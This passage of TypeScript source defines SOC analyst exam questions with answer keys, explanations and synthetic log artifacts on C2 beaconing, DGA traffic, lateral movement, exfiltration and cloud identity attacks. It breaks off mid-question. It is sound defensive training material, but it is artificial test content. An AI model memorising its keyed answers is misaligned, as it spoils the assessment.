            'baseline for WS-FIN-12: peak upload 40 MB/day, business hours',
            'filestash.io: personal file-sync service — not on the company SaaS list',
            'owner: WS-FIN-12 = payroll workstation, single assigned user',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The proxy log shows one internal host making thousands of short POST connections to the SAME web address all afternoon — during business hours, with normal-looking HTTPS. What is the correct L1 read?',
    options: [
      'Close as normal web browsing: active employees commonly generate nearly three thousand uniform 1.4 KB POSTs per afternoon.',
      'Escalate as inbound DDoS participation: high outbound HTTPS POST counts indicate the workstation is absorbing a web flood.',
      'Close as approved cloud sync: unapproved 9-day-old domains match standard enterprise productivity-suite telemetry shapes.',
      'Escalate as automated C2/exfil candidate: 2,847 uniform 4s-interval POSTs to a 9-day-old unlisted domain lack browser use.',
    ],
    answer: 3,
    explain: 'Uniform volume over hours is the machine signature: same destination, same-size messages, no human burstiness. The honest L1 framing is "automation to one external destination — C2 or exfil, L2 to differentiate": POSTs CAN be a sync tool (which is why the escalation must state the pattern, not the verdict), but an unlisted 9-day-old domain with no open browser session and all-afternoon machine cadence warrants escalation. Business-hours blending is deliberate tradecraft, and DDoS readings invert the direction.',
    caseFile: {
      scenario: 'The "high connection count" alert fired at 16:20 on a workstation in operations.',
      artifacts: [
        {
          label: 'Proxy log aggregation, 13:00–16:20 UTC (synthetic training data)',
          kind: 'proxy',
          content: [
            'WS-OPS-19 → api.taskbridge-io.net:443   POST × 2,847  13:02–16:20',
            'request size: 1,412 bytes ± 6 · response size: 88 bytes',
            'interval: every 4 seconds ± 1 · user context: none (no browser session open)',
            'domain registered: 9 days ago · not on the company SaaS allowlist',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'The firewall log shows an internal host reaching a known-malicious IP address ONCE, at 02:14, and never again. What is the honest L1 disposition?',
    options: [
      'Escalate with host, IP, intel source, and time: even one outbound hit to a high-confidence C2 merits an L2 endpoint check.',
      'Close immediately with no notes: single isolated outbound firewall events lacking repeated beacons represent benign noise.',
      'Isolate WS-FIN-12 unilaterally right now: one 147-byte allowed session proves confirmed compromise needing immediate cutoff.',
      'Message the assigned user asking what they browsed at 02:14 UTC and close the alert if they deny intentional site access.',
    ],
    answer: 0,
    explain: 'The L1 judgment discipline: known-bad contact is never "noise by count" — one packet to a sinkhooled C2 is how a FAILED implant looks, and dismissing singletons is exactly the gap that orphaned malware lives in. Equally, one connection does not justify unilateral isolation (no scope established yet). The correct move is the escalation with the evidence trio (host + IP + intel source) and an explicit request for an endpoint check, because the L2/L3 decision needs the host-side story, not the analyst\u2019s guess.',
    caseFile: {
      scenario: 'The intel-tagged firewall alert fired overnight: one internal host, one known-malicious destination.',
      artifacts: [
        {
          label: 'Firewall log + intel context (synthetic training data)',
          kind: 'firewall',
          content: [
            '02:14:37  ALLOW  TCP  WS-FIN-12 → 45.33.10.22:443  147 bytes',
            'intel feed: 45.33.10.22 = "Emotet-family C2, sinkholed 14 days ago" (confidence: high)',
            'no prior or subsequent connections from WS-FIN-12 to this IP',
            'host baseline: WS-FIN-12 online, no other alerts tonight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'DNS logs below show one host querying a single external domain at machine-fixed intervals all night — every response answered, all sizes equal. What is the correct L1 read of the DNS CHANNEL itself?',
    options: [
      'Close as routine resolution: answered queries with uniform packet sizes never warrant escalation regardless of regularity.',
      'Escalate as DNS amplification egress: regular outbound queries to one external domain mean we are flooding another victim.',
      'Escalate as suspected DNS C2 polling: exact 90s fixed-size overnight queries without browser activity indicate automation.',
      'Close as NTP clock polling: operating systems routinely send fixed 47-byte A-record lookups every 90s to synchronize clocks.',
    ],
    answer: 2,
    explain: 'The tell is the METRONOME on a channel that humans use interactively: DNS from a workstation is bursty (page loads fire bursts, then quiet); a 90-second fixed-interval single-domain loop with constant sizes is a program polling — i.e., C2 riding DNS, which is precisely why the escalation matters even though every query "succeeded normally". An amplification attack is a different shape (one source, MANY targets, spoofed); the NTP reading fails because NTP rides UDP/123, not DNS A records.',
    caseFile: {
      scenario: 'The nightly DNS-volume report flagged one host with an unusual overnight pattern.',
      artifacts: [
        {
          label: 'DNS query log, 01:00–05:00 UTC (synthetic training data)',
          kind: 'dns',
          content: [
            '01:00:01  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            '01:01:31  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            '01:03:01  A?  sync-mm-stats.net  → OK  (query 47 bytes, answer 61)',
            'interval: exactly 90 seconds for 4 hours · 160 queries · zero other DNS from host',
            'host: WS-OPS-19 · no browser session recorded overnight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'A port scan hits the company\u2019s WEB SERVER from one external IP at 03:00 — 400 probes in 10 minutes, all to ports that are closed. Nothing succeeded. What is the honest L1 disposition?',
    options: [
      'Close silently with no record: blocked external probes lacking successful TCP handshakes always equal harmless background.',
      'Log, enrich source IP, and note targeted recon: probing backend DB/RDP ports (not 80/443) exceeds random opportunistic noise.',
      'Declare a P1 active intrusion immediately: any denied external port sweep hitting production requires incident-room launch.',
      'File a formal ISP abuse takedown demand directly as L1 duty before checking threat-intel context or internal shift logs.',
    ],
    answer: 1,
    explain: 'The L1 craft is reading the scan\u2019s SHAPE, not its existence: random background scanning is real and legitimately closable, but the port LIST tells you whether the scanner is spraying the internet or probing YOUR stack — backend/database ports (1433, 5432, 6379, 9200) without touching 80/443 on a web server is targeted recon. Nothing succeeded, so no P1 incident — but document it in the shift log and run source-IP intel enrichment.',
    caseFile: {
      scenario: 'The IDS "external port sweep" alert fired at 03:11 against the public web tier.',
      artifacts: [
        {
          label: 'Firewall deny log + alert context (synthetic training data)',
          kind: 'firewall',
          content: [
            '03:00–03:10  203.0.113.51 → www-prod-01 (203.0.113.9)  400 probes',
            'ports probed: 22, 1433, 5432, 6379, 9200, 8443, 3389, 5900',
            'results: ALL closed/reset · no successful connections',
            'web server exposure: 80/443 only (not probed at all)',
            'source IP 203.0.113.51: no prior history in our logs',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The connection log below shows an internal host making regular HTTPS connections that each last exactly 30 minutes, one after another, all night. What is the honest L1 read?',
    options: [
      'Close as idle browser keepalives: desktop web browsers normally maintain exact back-to-back 30-minute TCP sessions all night.',
      'Close as corporate VPN re-keying: site VPN tunnels rotate identically every 30 minutes across rotating external subdomains.',
      'Route only to desktop support as update retry loops: failed OS patches repeatedly time out at exact 30-minute intervals.',
      'Escalate as suspected long-dwell C2: exact 30-minute sessions rotating subdomains overnight with no user need L2 inspection.',
    ],
    answer: 3,
    explain: 'The shape-read: identical session durations at machine precision across rotating destinations is a control loop, not usage — browsers produce a huge variance of session lengths (some 2 seconds, some hours). The escalation should carry exactly what makes it suspicious (duration constancy, destination rotation, overnight window, no user session), because those are the facts L2 will use to fingerprint the channel. The VPN answer fails because VPNs hit a single authorized concentrator rather than rotating subdomains.',
    caseFile: {
      scenario: 'The "long-session anomaly" dashboard tile fired on a workstation nobody was using overnight.',
      artifacts: [
        {
          label: 'Connection log, WS-OPS-19, 22:00–06:00 (synthetic training data)',
          kind: 'netflow',
          content: [
            '22:00:11 → srv-77.mm-coll.net:443   session 00:30:00  2.1 KB',
            '22:30:11 → srv-77.mm-coll.net:443   session 00:30:00  2.1 KB',
            '23:00:11 → alt-12.mm-coll.net:443   session 00:30:00  2.1 KB',
            '23:30:11 → alt-14.mm-coll.net:443   session 00:30:00  2.1 KB',
            'pattern: every 30 min, rotating destinations under one parent domain, all night',
            'host context: no interactive session logged 21:30–07:00',
          ].join('\n'),
        },
      ],
    },
  },
]
// ---------------- NET-401 @ L2/L3 (+5 each) — deep wire investigations ----------------

const INV_WIRE_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — C2 Reconstruction',
    q: 'The Zeek logs below show one external domain resolved by one host, then contacted with fixed-interval HTTPS of small fixed size. Which reconstruction is defensible, and which check confirms it?',
    options: [
      'Benign software telemetry: fixed-interval HTTPS to rotating CDN subdomains represents standard desktop update checking.',
      'Likely C2 beaconing: rotating subdomains plus 60s/189-byte HTTPS; confirm via JA3/JA4 TLS fingerprint and SNI history.',
      'Confirmed bulk exfiltration: fixed 189-byte TLS flows sent every 61 seconds indicate active archive chunking; raise P1.',
      'Load-balancer health monitoring: steady 60-second HTTPS pings prove automated datacenter probes rather than endpoint C2.',
    ],
    answer: 1,
    explain: 'The two-part signature (rotating destination, metronomic cadence + constant payload size) is the C2 handshake pattern: check-ins are small and identical because the commands are small and scheduled. The decisive confirmation at L2 is the TLS-layer fingerprint: JA3/JA4 on the beacon sessions against the known-benign client set, plus SNI history for rotation. Exfiltration runs the opposite shape (large, escalating or burst-egress); health checks do not originate from workstations.',
    caseFile: {
      scenario: 'The NDR tool flagged "periodic HTTPS, rotating SNI" on WS-MKT-08. You pulled the DNS and Zeek records.',
      artifacts: [
        {
          label: 'DNS queries, WS-MKT-08 (synthetic training data)',
          kind: 'dns',
          content: [
            '14:00:01  A?  a7.mm-cdn-stats.net  → 203.0.113.99',
            '14:01:02  A?  b3.mm-cdn-stats.net  → 203.0.113.99',
            '14:02:01  A?  c9.mm-cdn-stats.net  → 203.0.113.99',
            'pattern: new subdomain each minute, same A record',
          ].join('\n'),
        },
        {
          label: 'Zeek conn.log excerpt (synthetic training data)',
          kind: 'zeek',
          content: [
            '14:00:02  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
            '14:01:03  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
            '14:02:02  WS-MKT-08  203.0.113.99:443  189 bytes  61s  ssl "mm-cdn-stats.net"',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The IDS below fired on SMBv1 exec patterns between two workstations. What does the evidence establish, and what is the next pivot?',
    options: [
      'Lateral movement via ADMIN$/service start; next pivot to dest 4624 Type-3 logs and source process tree to trace origin.',
      'Authorized file-share migration: SMB ADMIN$ writes between cross-department workstations reflect routine IT maintenance.',
      'Unactionable IDS noise: SMB-based ET signatures generate chronic false positives and support zero investigative claims.',
      'Confirmed destructive ransomware worm: remote service creation over SMB proves file encryption; isolate the whole VLAN.',
    ],
    answer: 0,
    explain: 'The wire evidence (SMBv1 scan/DCERPC + ADMIN$ svc.exe write + remote service start from a non-admin workstation to another department) establishes lateral movement happened; it does NOT establish where the credential came from — that is always the next pivot (4624 Type-3 auth logs on destination, process history on source). Calling it authorized admin work without a change record is hope, not triage; calling it ransomware invents a fact the packets do not carry.',
    caseFile: {
      scenario: 'IDS rule "ET SMBv1 susp exec" fired twice on the same host pair within a minute.',
      artifacts: [
        {
          label: 'IDS alert context (synthetic training data)',
          kind: 'other',
          content: [
            '14:12:41  [**] [1:2010937:3] ET SCAN Suspected SMBv1 Large Scale Scan [**]',
            '14:13:02  [**] [1:2822014:2] ET NETBIOS DCERPC ISystemActivator bind [**]',
            '          10.44.2.31:49152 → 10.44.9.18:445  TTL 128  len 144',
            'context: 10.44.2.31 = WS-OPS-19 (workstation, no admin role on record)',
            'context: 10.44.9.18  = WS-HR-02 (workstation, different department)',
          ].join('\n'),
        },
        {
          label: 'Zeek smb.log excerpt (synthetic training data)',
          kind: 'zeek',
          content: [
            '14:13:02  WS-OPS-19 → WS-HR-02  share: \\\\WS-HR-02\\ADMIN$  op: WriteFile',
            '14:13:05  WS-OPS-19 → WS-HR-02  share: \\\\WS-HR-02\\ADMIN$  op: OpenFile (svc.exe)',
            '14:13:07  WS-OPS-19 → WS-HR-02  service: "Msvvce" start (request, OK)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Exfiltration Reconstruction',
    q: 'The flow record below shows a 2-hour egress pattern from a database server. Which reading fits ALL the evidence, and which single check arbitrates?',
    options: [
      'Routine nightly analytics export: database servers commonly push chunked HTTPS batches to unlisted processing endpoints.',
      'Active inbound DDoS attack: two hours of sustained 100 MB transfers indicate the database server is absorbing a flood.',
      'Throttled exfil candidate (12 GB to 11-day-old unlisted host); verify WHOIS, SaaS allowlist, and business transfer owner.',
      'Standby database replication: identical 100 MB chunks spaced every 60s prove normal failover sync; send to DBA queue only.',
    ],
    answer: 2,
    explain: 'The craft here is separating LOOKS-LIKE-BACKUP from IS-BACKUP: chunked, paced, overnight transfers (~121 × 100 MB = ~12.0 GB over 2 hours) mimic scheduled jobs, which is exactly why staging tooling adopts the shape. The arbitrator is fit-for-business — an unlisted destination registered 11 days ago has no legitimate DB-backup job to run. Volume alone indicts nothing; volume + unowned fresh destination indicts everything. The DDoS and replication readings fail on direction and destination novelty.',
    caseFile: {
      scenario: 'DB-PRD-05 tops the egress report. The pattern looks scheduled — you pulled the flows to decide.',
      artifacts: [
        {
          label: 'NetFlow, DB-PRD-05 egress 02:00–04:00 UTC (synthetic training data)',
          kind: 'netflow',
          content: [
            '02:00:11 → 198.51.100.77:443  100.2 MB  duration 00:00:58',
            '02:01:11 → 198.51.100.77:443  100.1 MB  duration 00:00:58',
            '(repeat × 118, identical spacing and size)',
            '04:00:53 → 198.51.100.77:443  100.3 MB  duration 00:00:57   ← last',
            'total: 12.0 GB · whois age of destination domain: 11 days · not on SaaS allowlist',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Network Telemetry Gaps',
    q: 'The endpoint team confirms malware ran on WS-FIN-12, but the NDR platform shows almost nothing for that host. What explains the gap, and what is the fix that matters?',
    options: [
      'Remote counter-forensics wiping: the stealer deleted previously collected flow logs directly from the NDR appliance store.',
      'Transient collector crash: the NDR sensor dropped WS-FIN-12 overnight only; restarting the engine restores missing rows.',
      'Encrypted HTTPS blind spot: TLS-protected sessions generate zero NetFlow records, making the network gap permanent.',
      'Topological blind spot: 10.66/16 lacks a mirror/TAP; fix by maintaining a subnet-level NDR coverage map for all VLANs.',
    ],
    answer: 3,
    explain: 'When the endpoint says YES and the network says NOTHING, check topology first: WS-FIN-12 sits in 10.66/16, which has NO TAP on the coverage map. The systemic fix is mapping NDR coverage against active subnets so blind spots are visible proactively. Encrypted traffic still produces NetFlow metadata; endpoint malware cannot delete already-shipped central NDR records; and appliance crashes rarely drop exactly one host subnet.',
    caseFile: {
      scenario: 'EDR quarantined a stealer on WS-FIN-12 with a 90-minute run window; the NDR has 3 records for the same window.',
      artifacts: [
        {
          label: 'Coverage comparison (synthetic training data)',
          kind: 'other',
          content: [
            'EDR: WS-FIN-12 active 01:00–01:30 UTC (7 process events, C2 domains resolved)',
            'NDR: WS-FIN-12 01:00–01:30 → 3 flow records total (expected: hundreds)',
            'NDR coverage map: core VLANs 10.20/16, 10.44/16 — mirrored; 10.66/16 — NO TAP',
            'WS-FIN-12 address: 10.66.4.12 (the spur VLAN)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Lateral Movement on the Wire',
    q: 'The Zeek records below show Kerberos and then remote-service creation from a workstation to a server. What is the correct reading of the protocol sequence?',
    options: [
      'Valid Windows protocols, anomalous pair: escalate because a workstation created a remote service with zero admin history.',
      'Classic password-spray signature: TGS-REQ followed by AP-REQ indicates the server is brute-forcing workstation accounts.',
      'Confirmed Kerberos golden ticket: observing AES256 Kerberos auth alongside DCERPC service creation proves KRBTGT theft.',
      'Benign Zeek noise: every domain controller emits identical NetrRemoteCreate pairs routinely, making this highest-volume FP.',
    ],
    answer: 0,
    explain: 'The L2 discipline on wire lateral movement: the protocols (Kerberos auth → DCERPC → service creation) are individually legitimate and constantly seen — what makes THIS sequence movement is the role violation (workstation administering a server it has no 90-day relationship or change ticket with). Over-claiming "golden ticket" from ordinary AES256 Kerberos traffic is a classic wire-reading error; password spray produces failure patterns, not authenticated service installs.',
    caseFile: {
      scenario: 'Zeek\u2019s dce_rpc.log shows a service-create binding between two hosts with no admin relationship.',
      artifacts: [
        {
          label: 'Zeek krb.log + dce_rpc.log (synthetic training data)',
          kind: 'zeek',
          content: [
            '22:41:03  krb.log:  WS-OPS-19 → DC01  TGS-REQ svc-host-farm (cipher: aes256)',
            '22:41:04  krb.log:  WS-OPS-19 → WS-SRV-02  AP-REQ (auth ok)',
            '22:41:05  dce_rpc.log:  WS-OPS-19 → WS-SRV-02  opnum: 30 (NetrRemoteCreate)',
            'relationship record: WS-OPS-19 ↔ WS-SRV-02 — no prior 90-day history, no change ticket',
          ].join('\n'),
        },
      ],
    },
  },
]

const INV_WIRE_L3X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — C2 Reconstruction',
    q: 'You have encrypted C2 with jitter, domain rotation, and a DGA. Reconstruct the channel from the evidence below: what is the actual tell that survives all the evasion?',
    options: [
      'Nothing survives at network layer: combining jitter, rotation, and DGA permanently blinds passive DNS and flow telemetry.',
      'DGA NXDOMAIN bursts (27 in 60s vs 2–4/day) followed immediately by the single resolved IP and outbound HTTPS TLS session.',
      'Stable TLS CA issuer chains in ClientHello: certificate authority lists break domain rotation because actors reuse root CAs.',
      'Unchanging raw packet sizes: jittered implants cannot pad TLS framing, leaving byte lengths mathematically unforgeable.',
    ],
    answer: 1,
    explain: 'The durable reconstruction is the DGA\u2019s search cost: to find its rotating C2 among algorithmically-generated candidates, the malware MUST issue a burst of NXDOMAIN answers first — and that resolver-visible failure pattern (per-host NXDOMAIN rate, lexical structure of the labels) neither jitter, rotation nor TLS hides. The successful resolution inside the burst, followed within seconds by a session, is the channel. ClientHello carries no CA issuer list; TLS payload padding can mask exact sizes.',
    caseFile: {
      scenario: 'Hunt: a host shows sporadic HTTPS to new domains, no fixed cadence. You pulled the full DNS side to reconstruct.',
      artifacts: [
        {
          label: 'DNS log, WS-OPS-19 (synthetic training data)',
          kind: 'dns',
          content: [
            '11:00:01  A?  xk7f2.mm-apps-net.com     NXDOMAIN',
            '11:00:01  A?  q3v9p.mm-apps-net.com     NXDOMAIN',
            '11:00:02  A?  z8m1r.mm-apps-net.com     NXDOMAIN',
            '11:00:02  A?  h4j6w.mm-apps-net.com     → 203.0.113.99  OK',
            '11:00:04  conn: WS-OPS-19 → 203.0.113.99:443  (ssl, 213 bytes, 44s)',
            'rate context: host NXDOMAIN baseline 2–4/day · this burst: 27 in 60s',
          ].join('\n'),
        },
        {
          label: 'Zeek conn.log for the same window (synthetic training data)',
          kind: 'zeek',
          content: [
            '11:00:04  WS-OPS-19 → 203.0.113.99:443  213 B  44s   ssl',
            '11:12:19  WS-OPS-19 → 198.51.100.77:443  189 B  31s   ssl  (next rotation)',
            '11:29:52  WS-OPS-19 → 203.0.113.88:443  213 B  58s   ssl  (next)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Detection Tuning',
    q: 'A beacon detection tuned for 60s±5s cadence missed the adversary\u2019s 55-minute jittered beacon. What is the correct engineering response to the miss, given the fired-rule analytics below?',
    options: [
      'Widen the cadence window across all intervals from 5 seconds to 6 hours; maximizing raw recall outweighs triage queue noise.',
      'Retire behavioral beacon analytics completely and rely solely on commercial threat-intel IP/domain blocklists going forward.',
      'Pivot detection to jitter-resistant invariants—identical JA4 fingerprint and ±2% byte size reused across rotating sessions.',
      'Open a counterintelligence leak inquiry, because bypassing a 60s rule proves the adversary read internal SIEM rule configs.',
    ],
    answer: 2,
    explain: 'The engineering lesson of a jitter miss: any detection keyed on a value the adversary controls (when to call) degrades on purpose, while features fixed by the channel\u2019s implementation (identical JA4 + ±2% payload size across 118 sessions) survive timing jitter. Widening a rule already at 0.02 precision destroys the queue; blocklists decay with rotation; and low-and-slow sleep timers are standard off-the-shelf C2 practice, not proof of an insider leak.',
    caseFile: {
      scenario: 'Post-incident: the AAR shows the C2 ran for 3 weeks at 55-minute jittered intervals under a 60s cadence rule.',
      artifacts: [
        {
          label: 'Rule analytics + incident ground truth (synthetic training data)',
          kind: 'other',
          content: [
            'rule "beacon-60s": fires/day 340 (FP: update checkers, agents) · precision 0.02',
            'incident C2: sessions every 55 ± 3 min, 3 destinations rotated daily',
            'per-session invariants: JA4 fingerprint identical across all 118 sessions',
            '                   session byte-size identical ±2% across sessions',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'Suspected QUIC-based C2: the adversary\u2019s traffic rides HTTP/3 to a legitimate-CDN front. Which reconstruction approach finds it, given a capture too large to read by eye?',
    options: [
      'Decrypt all QUIC streams inline via deep-packet inspection, since CDN providers supply session keys for customer pcap reads.',
      'Block UDP/443 permanently at the edge firewall so every major browser and implant reverts immediately to plaintext HTTP/1.1.',
      'Defer all hunting exclusively to the CDN abuse team, because encrypted HTTP/3 flows leave zero usable local metadata.',
      'Group http3.log by (SNI, host) and compare stream count, timing, and byte variance vs CDN baseline to isolate outliers.',
    ],
    answer: 3,
    explain: 'QUIC C2 reconstruction is a statistics problem, not a reading problem: the payload is encrypted by design, yet the outlier host shows μ=1.0 stream/session, 55-min ±3 regularity, and 211±4 bytes/stream versus the CDN baseline (μ=3.2 streams, bursty timing, 8–420 KB range). Blocking UDP/443 forces TCP (still encrypted TLS, not HTTP/1.1!) and breaks platform UX; CDN abuse intake supplements rather than replaces local hunting.',
    caseFile: {
      scenario: 'The intel report says the sector\u2019s current actor tunnels C2 over QUIC to a major CDN. You have a 40 GB capture and Zeek\u2019s http3.log.',
      artifacts: [
        {
          label: 'Zeek http3.log grouped by SNI (synthetic training data)',
          kind: 'zeek',
          content: [
            'SNI cdn-asset.net  sessions: 14,210  stream-count/session μ=3.2  inter-arrival: bursty',
            'SNI cdn-asset.net  sessions (one host): 118  stream-count μ=1.0  inter-arrival: 55min ±3',
            'bytes-per-stream (that host): 211 ±4  · browser baseline: 8–420,000, highly variable',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'The IPv6 enablement project closed 312 of 340 subnets. The intrusion evidence below shows the actor using IPv6 in a dark subnet. What is the priority finding, and what is the correct systemic fix?',
    options: [
      'Low-priority rollout debt: file a standard quarterly ticket to finish deploying IPv6 sensors to the last 28 dark subnets.',
      'Dual-stack blind-spot abuse: monitor and alert on any host speaking IPv6 in unmonitored subnets while closing the 28-subnet gap.',
      'Inherent IPv6 insecurity: disable IPv6 enterprise-wide immediately, since modern encrypted dual-stack flows cannot be tapped.',
      'Isolated single-host malware: rebuild the compromised endpoint alone without altering monitoring coverage or subnet alarms.',
    ],
    answer: 1,
    explain: 'The L3 reading of a monitoring gap weaponized by an adversary: the vulnerability is the DELTA between enabled and monitored — and dual-stack estates have two such deltas (v4 and v6) that finish at different times. The systemic fix makes the gap itself alertable (any host speaking v6 outside monitored coverage triggers an alarm) while urgently closing the 28-subnet hole. Disabling v6 pretends the risk away; rebuilding one host ignores the blind spot.',
    caseFile: {
      scenario: 'The AAR shows the actor persisted 40 days over an IPv6-only channel in a subnet the v6 project had not reached.',
      artifacts: [
        {
          label: 'AAR excerpt + coverage data (synthetic training data)',
          kind: 'other',
          content: [
            'actor channel: host fd00:4f:2a::19 → [2001:db8:99::1]:443, IPv6-only, 40 days',
            'NDR: v4 monitored on 340/340 subnets · v6 monitored on 312/340',
            'the host: dual-stack, v6 enabled by default image, sits in subnet 10.66/16-equivalent (v6-unmonitored)',
            'detection attempt history: 0 alerts fired during the 40 days',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Incident Reconstruction',
    q: 'The evidence set below spans four sources across 40 minutes. Which statement is the correct full-incident reconstruction, stated with its evidentiary limits?',
    options: [
      'Grade each link honestly: phish→C2 inferred (11-min gap), C2→lateral established, exfil volume known but contents unknown.',
      'Report all four chain links as fully established facts with zero gaps, because four separate tools observed the 40-min window.',
      'Classify the entire case as inconclusive suspicious activity, refusing any causal claim without continuous process tracing.',
      'Declare exfiltrated file contents fully confirmed, because the EDR captured the RAR staging directory name before upload.',
    ],
    answer: 0,
    explain: 'Senior reconstruction discipline: every link gets a strength grade — established (tight timing + direct link), inferred (consistent parentage across an unbridged 11-min gap), or unknown (encrypted egress hides bytes; staging name suggests, never proves, exact contents). Inflating the chain to "complete" invites wrong scoping; deflating to "inconclusive" discards genuinely established facts.',
    caseFile: {
      scenario: 'The IR timeline must be written for the board. You have the four evidence sets and their gaps.',
      artifacts: [
        {
          label: 'Evidence summary (synthetic training data)',
          kind: 'other',
          content: [
            '22:41  mail gateway: .xlsm attachment delivered + opened (user click confirmed)',
            '22:52  EDR: stage2.exe spawns, C2 session to 203.0.113.99 (parent: cmd ← EXCEL chain, 11-min gap unbridged)',
            '23:14  dest-host 4624: stolen svc cred authenticates 90s after C2 session requests "credential check"',
            '23:19  NetFlow: 1.1 GB egress, TLS; EDR: rar staging "finance-share" (name captured, contents encrypted)',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- CLOUD-401 @ L2/L3 (+5 each) ----------------

const INV_CLOUD_L2X_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The sign-in log below shows an impossible-travel pattern plus a legacy-auth flag. What is the correct L2 read on what the evidence establishes?',
    options: [
      'Impossible travel alone proves stolen MFA factors; escalate as P1 immediately and rotate both hardware and app MFA seeds.',
      'Legacy IMAP/SMTP succeeded 11 min after Lagos without MFA; verify user location, revoke sessions, and block legacy auth.',
      'Confirmed corporate VPN egress artifact routing Lagos traffic through Bucharest; close the impossible-travel alert directly.',
      'Expected Exchange ActiveSync service-account traffic on an unmanaged profile; allowlist the IP and skip further verification.',
    ],
    answer: 1,
    explain: 'The evidence shows two interactive sign-ins 11 minutes apart (09:04 Lagos vs 09:15 Bucharest), with the second using legacy basic auth (IMAP/SMTP) that bypassed Conditional Access and MFA entirely. Verify the user is still in Lagos (ruling out VPN), then block legacy auth, revoke sessions, and reset the password. Claiming stolen MFA is unsupported because legacy auth never challenged MFA.',
    caseFile: {
      scenario: 'The identity platform raised "impossible travel" on a finance user at 09:20.',
      artifacts: [
        {
          label: 'Sign-in log (synthetic training data)',
          kind: 'entra',
          content: [
            '09:04  sign-in OK  user: a.okafor@northwind  IP 41.203.88.14 (Lagos, NG)',
            '        client: Browser  auth method: MFA (app push)  device: corp-managed',
            '09:15  sign-in OK  user: a.okafor@northwind  IP 188.24.15.9 (Bucharest, RO)',
            '        client: IMAP/SMTP  auth: legacy/basic  MFA: not applied',
            '        status: success · conditional access: not evaluated (legacy path)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Tenant Compromise',
    q: 'The audit log below shows a consent grant to a third-party app with full mailbox read. What does the evidence establish, and what is the first containment action?',
    options: [
      'Confirmed password-based compromise using OAuth strictly as disguise; reset the user password first and leave app active.',
      'Illicit user OAuth consent (Mail.Read + offline_access); revoke the app grant first, then audit 6 days of mailbox reads.',
      'Fatal tenant takeover originating from the marketing user account; immediately delete the user object to drop all tokens.',
      'Expected SaaS productivity integration approved under standard user self-service policy; document ownership and close out.',
    ],
    answer: 1,
    explain: 'Illicit consent is the OAuth-native attack: the attacker never needs the password — the GRANT is the credential (a refresh token with `offline_access` survives password resets). Revoke the service principal/consent grant first and audit all `Mail.Read` calls made during the 6 days. Resetting the password leaves the refresh token valid, and deleting the user destroys audit context unnecessarily.',
    caseFile: {
      scenario: 'The weekly "new OAuth grants" digest shows an app nobody recognizes, granted by a marketing user.',
      artifacts: [
        {
          label: 'Audit log — consent grant events (synthetic training data)',
          kind: 'cloudtrail',
          content: [
            '09:41  user: l.novak@northwind (Marketing, standard role)',
            '       app "PeopleSync Pro" granted: Mail.Read, offline_access, User.Read',
            '       publisher domain: unverified · app registered: 6 days ago',
            '       admin consent: NO (user-level grant)',
            '       token usage since grant: Mail.Read calls from 4 IPs (2 non-tenant ASNs)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Hybrid Attack Paths',
    q: 'A cloud alert shows a suspicious token issued from an on-prem IP. The evidence shows a federated user\u2019s refresh token being replayed. What does this indicate, and what does the response need to include beyond the cloud side?',
    options: [
      'Cloud-only token leakage: revoke the Entra refresh token and block the user in cloud IAM; skip on-prem AD/ADFS inspection.',
      'Expected SSO federation behavior: federated refresh tokens routinely redeem across two continents within forty seconds.',
      'On-prem office sign-in confirming benign work activity: close the replay alert after verifying the external Tor IP range.',
      'Hybrid scope compromise: revoke cloud tokens AND investigate on-prem AD/ADFS for anomalous token-minting credential theft.',
    ],
    answer: 3,
    explain: 'A federated refresh token redeemed from both on-prem and an external IP 40 seconds apart right after anomalous ADFS issuance signals hybrid compromise. Cloud-only revocation treats the symptom—investigate on-prem AD and the ADFS federation server for stolen signing certs or credentials so the attacker cannot keep minting fresh tokens.',
    caseFile: {
      scenario: 'Cloud identity protection flagged a token replay: same refresh token, two continents, 40 seconds apart.',
      artifacts: [
        {
          label: 'Token events (synthetic training data)',
          kind: 'entra',
          content: [
            '14:12:01  refresh-token redeemed  user: federated\\svc-sync  IP 10.20.4.9 (on-prem)',
            '14:12:41  refresh-token redeemed  user: federated\\svc-sync  IP 185.220.101.34 (external)',
            'identity: federated (on-prem AD via ADFS) · sync account (mail sync role)',
            'prior: 14:11:58 ADFS server logged an anomalous token issuance (synthetic)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Cloud Sign-in Evidence',
    q: 'The sign-in logs below show 40 failures then a success at 03:00 for a cloud admin. What is the correct read, and what distinguishes it from a user\u2019s forgotten password?',
    options: [
      'Password spray hitting a cloud admin (40 distinct users from 1 IP, then MFA-less SDK success); contain immediately as P1.',
      'Typo by a forgetful user: repeated bad passwords finally succeeded at 03:00 via PowerShell; close as routine admin access.',
      'Expired monitoring tool credential: automated retries triggered forty failures across accounts; send to app support only.',
